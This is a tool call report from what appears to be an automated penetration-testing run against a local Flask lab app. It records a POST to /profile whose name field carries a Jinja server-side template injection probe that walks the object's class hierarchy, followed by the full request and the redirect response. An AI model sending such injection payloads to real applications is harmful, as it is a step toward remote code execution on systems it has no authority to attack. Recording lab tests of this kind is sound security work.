# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-5
- **Identifier**: test_self_class_mro_safe_read
- **Call ID**: 3ELETX1TMWv1bi5FJYlKFv2HWPn

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ'
https: auto
method: POST
post-params: name={% if self.__class__.__mro__[1] %}{{1}}{% endif %}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32789/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32789/profile)
[info] request packet (503 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32789
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ
Content-Type: application/x-www-form-urlencoded
Content-Length: 184

name=%7B%25+if+self.__class__.__mro__%5B1%5D+%25%7D%7B%7B1%7D%7D%7B%25+endif+%25%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32789 is open
[info] dns: 151ns, connect: 131.565µs, server: 16.924086ms, total: 28.172376ms
[info] response: HTTP/1.1 302 FOUND (body size: 197)
[info] request packet [size:503] saved to /home/djx/yakit-projects/temp/http-request-1619763157.txt
[info] response packet [size:469] saved to /home/djx/yakit-projects/temp/http-response-581487940.txt
[info] response packet (469 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 06:24:17 GMT
Content-Type: text/html; charset=utf-8
Location: /home
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 197

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/home">/home</a>. If not, click the link.

``````````

## STDERR

(empty)
